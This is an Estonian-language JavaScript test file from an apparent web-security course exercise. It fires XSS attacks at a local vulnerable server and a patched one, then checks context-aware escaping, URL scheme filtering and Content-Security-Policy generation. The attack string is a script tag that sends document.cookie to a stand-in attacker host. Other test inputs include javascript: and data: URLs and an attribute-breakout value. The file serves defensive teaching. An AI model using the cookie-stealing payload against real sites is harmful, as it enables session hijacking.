// C12 Ex2 — ETTE ANTUD proovijooks.  node check-xss.js
//
// ★ Jookseb PÄRIS serverite vastu (vulnerable-server.js) — sama rünnak
//   mõlema poole peale, ja vahe on mõõdetav.
import { start } from './vulnerable-server.js';
import * as X from '../security/xss.js';

let ok = 0; const broken = [];
const on = (t, a, b) => { (JSON.stringify(a) === JSON.stringify(b)) ? ok++
  : broken.push(`${t}: sain ${JSON.stringify(a)}, ootasin ${JSON.stringify(b)}`); };

const WATCHDOG_MS = Number(process.env.WATCHDOG_MS ?? 60000);
setTimeout(() => {
  console.log(`   !! JOOKS RIPUB üle ${WATCHDOG_MS / 1000} s.`);
  process.exit(1);
}, WATCHDOG_MS);

// ── 1. KOLM LIIKI ───────────────────────────────────────────────────────
on('★ kolm liiki on kirjeldatud', Object.keys(X.KINDS).length, 3);
on('★★ salvestatud jõuab KÕIGINI, ka administraatorini',
   X.KINDS.stored.toWhom.includes('KÕIK'), true);
on('★★ DOM-põhist server EI NÄE üldse',
   X.KINDS.dom_based.where.includes('ei näe'), true);
on('★ peegeldatud kestab ühe päringu', X.KINDS.reflected.lifetime, 'üks päring');

// ── 2. ★★ PÄRIS RÜNNAK KAHE SERVERI VASTU ───────────────────────────────
const s = await start();
const ATTACK = '<script>fetch("https://kuri.ee/?c="+document.cookie)</script>';

const reflection = async (base) =>
  (await fetch(`${base}/search?q=${encodeURIComponent(ATTACK)}`)).text();
const h1 = await reflection(s.vulnerable);
const p1 = await reflection(s.fixed);

console.log(`   peegeldatud XSS: haavatav ${h1.includes('<script>') ? 'SÜSTITUD' : 'blokeeritud'}` +
            `  |  parandatud ${p1.includes('<script>') ? 'SÜSTITUD' : 'blokeeritud'}`);
on('★★★ HAAVATAV server peegeldas skripti TOORELT tagasi',
   h1.includes('<script>fetch('), true);
on('★★★ PARANDATUD server andis sama sisendi PÕGENDATULT',
   [p1.includes('<script>fetch('), p1.includes('&lt;script&gt;')], [false, true]);
on('★ parandatud tagastas LOETAVA teksti',
   p1.includes('Otsing:'), true);

// ★★ SALVESTATUD XSS: sisend läheb MEIE OMA andmebaasi ja sealt igale vaatajale.
await fetch(`${s.vulnerable}/comments`, {
  method: 'POST', headers: { 'content-type': 'application/json' },
  body: JSON.stringify({ text: ATTACK }) });
const h2 = await (await fetch(`${s.vulnerable}/comments`)).text();
const p2 = await (await fetch(`${s.fixed}/comments`)).text();
on('★★★ SAMA kommentaar: haavatav väljastab ta skriptina',
   h2.includes('<script>fetch('), true);
on('★★★ ja parandatud tekstina — vahe on AINULT väljastamises',
   p2.includes('&lt;script&gt;'), true);
console.log('   salvestatud XSS: sama rida andmebaasis, kaks eri väljundit');

// ── 3. ÕIGE API JA PÕGENDAMINE ──────────────────────────────────────────
on('★ tekstile on textContent', X.RIGHT_API.text.includes('textContent'), true);
on('★★ innerHTML on VALE nimekirjas', X.WRONG_API.text.includes('innerHTML'), true);
on('★ eval ja new Function on „worse“ all',
   X.WRONG_API.worse.includes('eval'), true);

// ★ HTML-i põgendaja on ette antud (materials/escape.js). Kontrollitakse
//   järgmist kihti: KONTEKST, kuhu väärtus läheb.
on('★ tekst: HTML-i põgendus', X.escapeFor('text', '<b>'), '&lt;b&gt;');
on('★★ atribuut: jutumärk ei lõpeta atribuuti',
   X.escapeFor('attribute', '" onmouseover="x'), '&quot; onmouseover=&quot;x');
on('★★★ URL: javascript: asendatakse, mitte ei põgendata',
   X.escapeFor('url', 'javascript:alert(1)'), '#');
on('★★ URL: lubatud aadress põgendatakse atribuudiks',
   X.escapeFor('url', 'https://piletikassa.ee/?a=1&b=2'), 'https://piletikassa.ee/?a=1&amp;b=2');
const inScript = X.escapeFor('script', '</script><script>alert(1)</script>');
on('★★★ skript: </script> ei pääse plokist välja', inScript.includes('<'), false);
on('★★ skript: väärtus tuleb JSON-ina muutmata tagasi (HTML-i põgendus oleks VALE)',
   JSON.parse(X.escapeFor('script', 'a & "b" <c>')), 'a & "b" <c>');
on('★ tundmatu kontekst VISKAB',
   (() => { try { X.escapeFor('css', 'x'); return 'ei visanud'; } catch { return 'viskas'; } })(),
   'viskas');

// ── 4. ★★★ javascript: ON SKEEM, MITTE TEKST ────────────────────────────
on('★ https on ohutu', X.isSafeUrl('https://piletikassa.ee/x'), true);
on('★ suhteline tee on ohutu', X.isSafeUrl('/orders/42'), true);
on('★★★ javascript: EI OLE ohutu', X.isSafeUrl('javascript:alert(1)'), false);
on('★★★ ka suurte tähtedega mitte', X.isSafeUrl('JaVaScRiPt:alert(1)'), false);
on('★★ data: EI OLE ohutu', X.isSafeUrl('data:text/html,<script>1</script>'), false);
on('★ prügi on suhteline tee — ohutu', X.isSafeUrl('%%%'), true);

// ── 5. KUS PÕGENDADA ────────────────────────────────────────────────────
on('★★ inStore on TOORES väärtus', X.RULE.inStore, 'toores väärtus');
on('★★ sisendis valideeritakse KUJU, ei põgendata',
   X.RULE.inInput.includes('ära põgenda'), true);
on('★ väljundis põgendatakse KONTEKSTI järgi',
   X.RULE.inOutput.includes('konteksti'), true);

// ── 6. ★★ CSP PILETIKASSA LEHE RESSURSSIDEST ───────────────────────────
// ★ Direktiivi allikad loetakse hulgana: järjekord poliitikas ei loe.
const directive = (csp, name) => {
  const row = String(csp).split(';').map((r) => r.trim().split(/\s+/))
    .find((parts) => parts[0] === name);
  return row ? row.slice(1).sort().join(' ') : null;
};
on('★ Piletikassa leht laeb skripte, stiile, pilte ja andmeid',
   ['script', 'style', 'img', 'connect'].every((k) => (X.PAGE[k] ?? []).length > 0), true);
const own = X.cspFor(X.PAGE);
on('★★ vaikimisi ei ole lubatud midagi', directive(own, 'default-src'), "'none'");
on('★★ skriptid tulevad lehe enda päritolust', directive(own, 'script-src'), "'self'");
on('★★ mida leht ei lae, on keelatud — fonte ta ei lae', directive(own, 'font-src'), "'none'");
on('★★ objekte samuti mitte', directive(own, 'object-src'), "'none'");
on('★★ keegi ei tohi lehte raami panna', directive(own, 'frame-ancestors'), "'none'");
on('★ Piletikassa poliitika läbib hindaja', X.gradeCsp(own).ok, true);

// ★★ Teine leht (kontrolli oma andmed): võõras skript ja data:-pilt.
const other = X.cspFor({
  script: ['https://cdn.jsdelivr.net/npm/chart.js', '/charts.js'],
  img: ['data:image/png;base64,iVBORw0KGgo=', '/logo.png'],
  framedBy: ['https://partner.example'],
}, { origin: 'https://kassa.example' });
on('★★★ võõras skript tuleb poliitikasse PÄRITOLUNA, mitte failina',
   directive(other, 'script-src'), "'self' https://cdn.jsdelivr.net");
on('★★ data:-pilt annab data:, oma pilt annab self',
   directive(other, 'img-src'), "'self' data:");
on('★ raamida tohib ainult nimetatud partner',
   directive(other, 'frame-ancestors'), 'https://partner.example');
on('★ tühi leht: kõik on keelatud',
   directive(X.cspFor({}), 'connect-src'), "'none'");

const nonceCsp = X.cspFor(X.PAGE, { nonce: 'abc123' });
on('★ nonce jõuab script-src-i', directive(nonceCsp, 'script-src'), "'nonce-abc123' 'self'");
on('★★ ja siis EI OLE unsafe-inline', X.gradeCsp(nonceCsp).ok, true);

const lenient = "default-src 'self'; script-src 'self' 'unsafe-inline'; object-src 'none'";
on('★★★ unsafe-inline TÜHISTAB CSP mõtte', X.gradeCsp(lenient).ok, false);
on('   ja hindaja ütleb, MIKS',
   (X.gradeCsp(lenient).warnings[0] ?? '').includes('TÜHISTAB'), true);
on('★ default-src puudumine on hoiatus',
   X.gradeCsp("script-src 'self'").warnings.some((x) => x.includes('default-src')), true);
on('★ metamärk lähtekohas on hoiatus',
   X.gradeCsp("default-src *; object-src 'none'").ok, false);

// ★ PÄRIS SERVER SAADAB CSP PÄISE, haavatav mitte.
const vulnHeaders = (await fetch(`${s.vulnerable}/health`)).headers;
const fixedHeaders = (await fetch(`${s.fixed}/health`)).headers;
on('★★ haavatav server ei saada CSP-d', vulnHeaders.get('content-security-policy'), null);
on('★★ parandatud saadab', Boolean(fixedHeaders.get('content-security-policy')), true);

await s.close();
console.log(`${ok} kontrolli OK` + (broken.length ? `, ${broken.length} KATKI` : ''));
broken.forEach((x) => console.log('   !! ' + x));
process.exit(broken.length ? 1 : 0);
